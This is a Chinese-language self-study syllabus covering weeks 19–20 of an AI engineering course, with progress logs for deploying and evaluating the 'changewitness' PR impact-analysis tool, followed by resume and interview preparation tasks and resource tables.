| 19c | 部署：前端镜像 + docker-compose 一条命令起来；dev / prod 配置；compose 里的 kill -9 和重启测试 |
| 19d | 性能与成本基线：真实模型的首事件 / 首 token / 总时长 / token / 成本；假模型并发压测；量完再决定要不要优化 |
| 19e | 产品验收：v2 在 test 上的分数 + 交叉验证；OTel 接进产品，故障注入证明能定位到步骤；核心必做验收逐条给证据 |
| 19f | **PR 影响报告（产品核心业务逻辑）**：改动 → 受影响的方法（确认 / 推测 / 无法解析）→ **哪些测试会跑到这些方法、哪些受影响的方法没有任何测试**
  → 按改动内容分风险等级（公开 API、删代码、鉴权等，小记 945920）→ 给评审人的检查清单。确定性的部分不用模型；
  测试映射用真实的覆盖率数据当 ground truth（标准答案：在 httpx / starlette 上按测试跑一遍 coverage，记下每个测试执行到的函数），量静态调用图的 precision（精确率）/ recall（召回率） |
| 19g | **GitHub Action**：在 GitHub 的 runner 里直接跑 changewitness（仓库就是 checkout 出来的代码，模型 key 放仓库 secret，不需要我们部署服务），
  PR 上发一条带证据的影响报告评论，再次推送时更新同一条、不刷屏；在 changewitness 仓库上开真实 PR 验收 |
| 19h | CI：GitHub Actions 跑全部不花钱的检查 |
| 19i | 作品集：产品 README（开头放"用我们的工具 vs 只给文档 vs 不给工具"的对比数字）+ 截图、架构文档（ADR）、Demo 视频、changewitness 首次提交（MIT）；周总结 |

**19f / 19g 为什么加（2026-12-15 用户要求"要有自己的产品业务逻辑和亮点，不做只能看的玩具"）：** GitHub 上同类项目（ImpactScope 两个）都从 PR 进入；
编码 Agent（Claude Code、Cursor）也能回答"改这里影响什么"。本产品的差异是**能核对**：结论附可核对的证据、调用关系分三类、
测试映射有覆盖率数据当标准答案、全部有评估数字。PR 是用户真正需要这个结论的地方，所以入口放在 PR 上，网页是查看详情和审批的地方。

**进展（随任务更新）：**
- 19a（2026-12-15）：后端 `Accounts`（scrypt 密码、每个用户自己的会话 token）+ `/v1/auth/*`；BFF 只把 token 放进 httpOnly cookie、不再持有 key；
  `proxy.ts` 查 Origin 和登录状态。发现 `request.nextUrl.origin` 报的是 localhost（同站 POST 全被拒）、一次页面浏览约 5 次后端调用（API 客户端的桶只够 4 次快速浏览，会话另设桶）、
  停止被 429 拒后按钮卡死。pytest 86、Playwright 12。见 week19 notes §1
- 19b（2026-12-15）：`proxy.ts` 每个页面一个 nonce 的 CSP（`img-src 'self'`、`frame-ancestors 'none'`、`form-action 'self'` 等）+ next.config 的安全响应头。
  用 18d 攻击表复测：两个库的默认配置照样把 `<img>` 放进页面，但攻击者收到的请求从 2 / 3 次变成 0，全部是浏览器按 img-src 拦下的。
  加 CSP 后发现登出的重定向去了 localhost（`form-action` 拦下），改成相对地址。e2e 13 个、所有流程 0 个 CSP 违规。见 week19 notes §2
- 19c（2026-12-15）：前端镜像（standalone，290 MB）+ `apps/compose.yaml`（只发布前端端口、命名卷、只读根文件系统、健康检查）+ `.env.example`；
  模型改成配置：通用 `openai/` 平台 + `EMBEDDING_BASE_URL` + `RERANK_MODEL`，只用本机 Ollama 也答对了影响分析题。
  compose 里真实模型任务通过；任务中途 kill -9 uvicorn 5/5 恢复、0 丢 0 重；`down` 再 `up` 数据都在。
  发现 compose 传空字符串让 `??` 失效（容器里所有登录 403）、停止测试在机器忙时不稳。见 week19 notes §3
- 19d（2026-12-15）：dev 20 道题经 compose 跑真实模型：deepseek-v4.1-flash-1214 18/20、SCNet-Max 18/20；95% 以上时间在模型调用；第一个状态事件约 35 毫秒，
  影响分析约 9 秒、文档问答约 27 秒；不算缓存每任务约 ¥0.037（百炼前缀缓存实测覆盖 80-99% 输入，真实更低）。
  假模型压测：默认 4 个后台线程吞吐停在每分钟约 51 个任务，加到 16 个约 162 个。虚拟滚动、Redis、PostgreSQL 按数据都不做。见 week19 notes §4
- 19e（2026-12-15）：v2 第一次跑 test（SCNet-Max，60 题 × 3 次）：pass@1 98% [95%, 100%]、pass^3 95%；比 v1 +8 [+0, +18]，和 v2_prompt 分不开（httpx 上本来就一样）；
  deepseek-v4.1-flash-1214 在影响分析题上复核 v2 16/16、v1 15/16，v2 少 38% token。产品加了 OTel（`runtime/otel.py`，GenAI 语义约定），
  故障注入时失败的那次模型调用在 Phoenix 里是红的；发现 SIGTERM 退出前不 flush 会丢掉全部 span。核心必做的产品能力 4 条逐条给了证据。见 week19 notes §5
- 19f（2026-12-15）：确定性的 PR 影响报告（`domain/pr_report.py` + 命令行 + 接口）。用 httpx / starlette 真实的按测试覆盖率当标准答案：
  静态测试映射改进后（星号导入、测试代码的局部变量类型）httpx test 一半 precision 0.71 / recall 0.33，starlette 0.84 / 0.12——静态方法不能说"没有测试"。
  变异测试 20 个函数：只跑覆盖率列出的测试抓住 20/20（失败和全量完全一样，中位数 0.9 秒 vs 全量 10.8 秒），静态列表 11/20。见 week19 notes §6
- 19g（2026-12-15）：独立仓库 https://github.com/python-qiang/changewitness （全新提交、MIT、中英文 README、架构 / 评估 / 安全文档；包改名 `changewitness`，后端目录 `apps/backend`）。
  composite Action（只用标准库，不装依赖）+ 评论 upsert。PR #1 验收：评论 1 条，覆盖率列出执行了改动代码的测试；再推一次，同一条评论被更新。
  发现嵌套的路由函数被算到 `create_app` 头上，受影响列表偏宽。见 week19 notes §7
- 19h（2026-12-15）：changewitness 的 `ci.yml`：backend（ruff、pytest 100 含契约和评估门槛、只用标准库跑报告）/ web（typecheck、vitest、构建、Playwright 13）/ images（构建 + 镜像检查），第一次运行全部通过。见 week19 notes §8
- 19i（2026-12-15）：changewitness 的中英文 README、`docs/architecture.md`（11 条决策）、`docs/evaluation.md`、SECURITY / CONTRIBUTING；Demo 用 Playwright 在 compose 上走真实流程拼成 GIF
  （Playwright 录屏要的 ffmpeg 版本对不上，没从外网下载）。周总结 week19 notes §10，语雀已发布周笔记和理论文档《问: 一个 AI 产品, 怎么让人敢信它的结论? …》

**实际完成情况（2026-12-15）：** 9 个任务（19a-19i），结果见 `src/week19_integration/docs/notes.md`。和复审块的出入：用户要求加了 19f PR 影响报告和 19g GitHub Action（原 19f / 19g 顺延为 19h / 19i）；
独立仓库叫 changewitness，包改名 `changewitness`、后端目录 `apps/backend`；Demo 是 GIF 不是视频；云部署、Redis、自动 Patch → PR 没做。

#### 本周验收标准

**核心必做：**

- [x]  上面的产品能力验收全部通过
- [x]  Docker 一键部署方案可用（docker-compose 本地可复现）（19c）
- [x]  有基本性能数据（TTFT、单次任务延迟与成本）（19d）
- [x]  README 和架构文档完整（changewitness：README 中英文、docs/architecture.md、evaluation、SECURITY、CONTRIBUTING）
- [x]  Demo 视频录制完成（GIF：docs/demo.gif，脚本 19i_demo.py 可重录）

**可选增强（有余力再做）：**

- [ ]  部署到云平台，可公网访问
- [ ]  Redis 缓存、完整 GitHub Actions CI/CD（CI 已做，19h；Redis 按 19d 的数据不做；不做自动部署）
- [ ]  生成 Patch → 隔离环境跑测试 → 人工审批后生成 PR

---

### 第 20 周：简历更新与面试准备

> **本周内容：**
> 1. [简历重塑](#1-简历重塑)  
> 2. [面试准备](#2-面试准备)  
> 3. [持续学习路线](#3-持续学习路线)  



**课时：5天 | 技术点：15项 | 学习方式：总结输出**

#### 学习目标

- 01_将 20 周的学习成果转化为简历亮点
- 02_准备 AI Engineer 岗位的常见面试题
- 03_能清晰地讲述项目的技术决策与权衡
- 04_建立持续学习的习惯和信息源
- 05_明确下一步的进阶方向

#### 主讲内容

##### 1. 简历重塑

**技术点：**

- 01_从"JS/Python 开发"转变为"AI 应用工程师"的定位
- 02_项目描述的 STAR 法则：Situation、Task、Action、Result
- 03_量化成果：RAG 准确率提升 X%、响应延迟降低 Y%
- 04_技术关键词：LangChain、LangGraph、RAG、Agent、MCP、Vector DB
- 05_GitHub 项目链接 + Demo 链接

**练习任务：**

```
任务1：重写简历的技术栈部分，突出 AI 相关技能
任务2：用 STAR 法则描述你的 RAG 项目和 Agent 项目
任务3：整理所有可量化的成果数据
任务4：请朋友/同事 Review 你的简历
```

##### 2. 面试准备

**技术点：**

- 06_RAG 相关：分块策略、检索优化、评估指标
- 07_Agent 相关：ReAct 原理、LangGraph 状态机、工具调用
- 08_工程相关：可观测性、评估体系、成本控制
- 09_系统设计：如何设计一个企业级 RAG 系统
- 10_编码题：手写 Function Calling 流程、手写 RAG Pipeline

**练习任务：**

```
任务1：准备 20 个 AI Engineer 常见面试题的答案
任务2：练习白板画系统架构图（RAG 系统、Agent 系统）
任务3：准备 3 个"项目中遇到的难题及解决方案"的故事
任务4：模拟面试：让朋友问你技术问题，练习口头表达
```

##### 3. 持续学习路线

**技术点：**

- 11_信息源：AI 领域的优质博客、Newsletter、GitHub 仓库
- 12_进阶方向一：模型微调（LoRA、QLoRA）
- 13_进阶方向二：多 Agent 系统（CrewAI、AutoGen）
- 14_进阶方向三：AI Infra（模型部署、推理优化、vLLM）
- 15_社区参与：开源贡献、技术博客、分享

**练习任务：**

```
任务1：订阅 5 个 AI 领域的优质信息源
任务2：选择一个进阶方向，制定下一个 4 周的学习计划
任务3：写一篇技术博客，分享你 20 周的学习心得
任务4：在 GitHub 上给一个 AI 开源项目提一个 PR（哪怕只是修文档）
```

#### 北极星对齐（D2 补充，开课时再细化）

作品集和面试叙事都围绕同一个产品，用数据回答：

- 产品解决了什么问题？为什么选这个架构？
- 为什么用 Single-Agent / Multi-Agent？（第 13 周对比数据）
- Harness 解决了哪些真实失败？（第 15 周）
- 检索质量、证据准确率、影响范围召回率是多少？（第 16 周）
- 单次任务的成本和延迟是多少？
- 价值主张不用未经验证的数字（如"效率提升 30%"），只用评估集数据说话

**追加验收：**

- [x]  架构图、技术决策文档、评估报告、成本/延迟报告、Demo 视频都基于同一个产品（ChangeWitness：`docs/architecture.md`、`docs/evaluation.md`、README 的延迟与成本、`docs/demo.gif`）

#### 开课复审（2026-12-16）

- 新增"工作中的真实 AI 项目"轨道：在公司团队里真的做一个文档助手（检索带出处 → 影响分析 → 写设计和文档草稿 → 评审），用它和 changewitness 两个项目的真实数据写简历、准备面试。
  它处理的是公司内部文档，计划、代码和笔记都在本地私有仓库，公开仓库只记这一行
- 简历与面试（原 §1-3）放在本周最后做

**实际完成情况（2026-12-28）：** 结果见 `src/week20_career/docs/notes.md`（§7 本周总结、§8 20 周总结）。和原大纲的出入：
- 工作中的真实项目完成（细节在私有仓库）；面试用一份脱敏手册
- §1 简历：做成"事实账本 + 按事实编号核对数字"，定制简历只能从账本里取；外加一个自用的求职 Skill（搜岗位、粗筛、一行初筛、按 JD 定制简历、投递记录），BOSS / 智联拒绝自动化，改为手动收件箱
- §2 面试准备：题库整理进个人 LLM Wiki（私有），按"题 → 骨架 → 自己的证据"；六关追问、三轮真题、简历反向设问、异常场景
- §3 持续学习：按 JD 里自己缺证据的要求排（微调、向量库生产经验、英文面试）；学习总结发在语雀《问: 从软件开发转 AI 应用工程 20 周, 最有用的是什么? 哪些结论和预期相反?》
- 还没做：英文版简历和故事、模拟面试

#### 本周验收标准

- [x]  简历更新完成，突出 AI Engineer 定位
- [x]  准备了 20+ 面试题答案（三轮真题 52 道、六关追问、简历反向设问）
- [ ]  能流畅地讲述项目的技术决策（材料已备好，模拟面试还没做）
- [x]  确定了下一步的进阶方向（notes §6）
- [x]  产出一篇学习总结博客（语雀，12 面试准备）

---

## 附录

### 推荐资源


| 类别 | 资源                          | 说明                                      |
| ---- | ----------------------------- | ----------------------------------------- |
| 文档 | LangChain 官方文档            | https://python.langchain.com              |
| 文档 | LangGraph 官方文档            | https://langchain-ai.github.io/langgraph/ |
| 文档 | MCP 协议规范                  | https://modelcontextprotocol.io           |
| 课程 | DeepLearning.AI Short Courses | 免费短课，质量极高                        |
| 社区 | LangChain Discord             | 问题讨论和最新动态                        |
| 工具 | Ollama                        | https://ollama.ai 本地模型                |
| 工具 | LangSmith                     | https://smith.langchain.com 可观测性      |
| 评估 | Ragas                         | https://docs.ragas.io RAG 评估            |

### 每周时间分配建议


| 活动     | 时间占比 | 说明               |
| -------- | -------- | ------------------ |
| 动手编码 | 60%      | 写代码、跑实验     |
| 阅读文档 | 20%      | 官方文档、源码     |
| 总结输出 | 10%      | 笔记、博客、速查表 |
| 社区交流 | 10%      | 提问、回答、讨论   |

### 硬件要求


| 配置 | 最低要求                  | 推荐配置         |
| ---- | ------------------------- | ---------------- |
| RAM  | 16GB                      | 32GB             |
| 存储 | 50GB 可用空间             | 100GB SSD        |
| GPU  | 无（用 CPU 跑 Ollama 7B） | NVIDIA 8GB+ 显存 |
| 网络 | 能访问 API                | 稳定的国际网络   |

### 费用预估


| 项目       | 费用         | 说明                   |
| ---------- | ------------ | ---------------------- |
| 大模型 API | ¥100-300/月 | DeepSeek 很便宜，够用  |
| 云部署     | ¥0-50/月    | 免费额度通常够学习用   |
| 工具订阅   | ¥0          | LangSmith 免费额度够用 |
| 总计       | ¥100-350/月 | 比报班便宜 100 倍      |

---

> 最后一句话：**这份大纲的价值不在于"看完"，而在于"做完"。每一周都有明确的验收标准，做到了就往下走，做不到就多花几天。节奏是你自己的，但标准不能降。**
